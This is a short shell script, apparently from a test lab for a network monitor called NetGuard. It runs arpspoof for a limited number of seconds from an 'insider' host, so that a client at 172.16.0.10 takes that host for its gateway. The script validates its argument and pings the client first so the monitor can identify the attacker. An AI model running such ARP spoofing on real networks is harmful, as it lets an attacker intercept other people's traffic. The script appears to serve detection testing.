#!/bin/sh
# ARP spoofing (MUST). Runs in ng-insider (172.16.0.20), same LAN as the client.
# Tells the client "172.16.0.1 (the gateway) is at <insider MAC>". Usage: arpspoof.sh [seconds]
SECS=${1:-10}
case "$SECS" in ''|*[!0-9]*) SECS=0 ;; esac   # not a number: refused below (timeout 0 = forever)
[ "$SECS" -ge 1 ] || { echo "usage: arpspoof.sh [seconds, a whole number >= 1], got '$1'" >&2; exit 2; }
# announce our real address first (as any PC does), so NetGuard can name the attacker's IP
ping -c 1 -W 1 172.16.0.10 >/dev/null 2>&1
exec timeout "$SECS" arpspoof -i eth0 -t 172.16.0.10 172.16.0.1
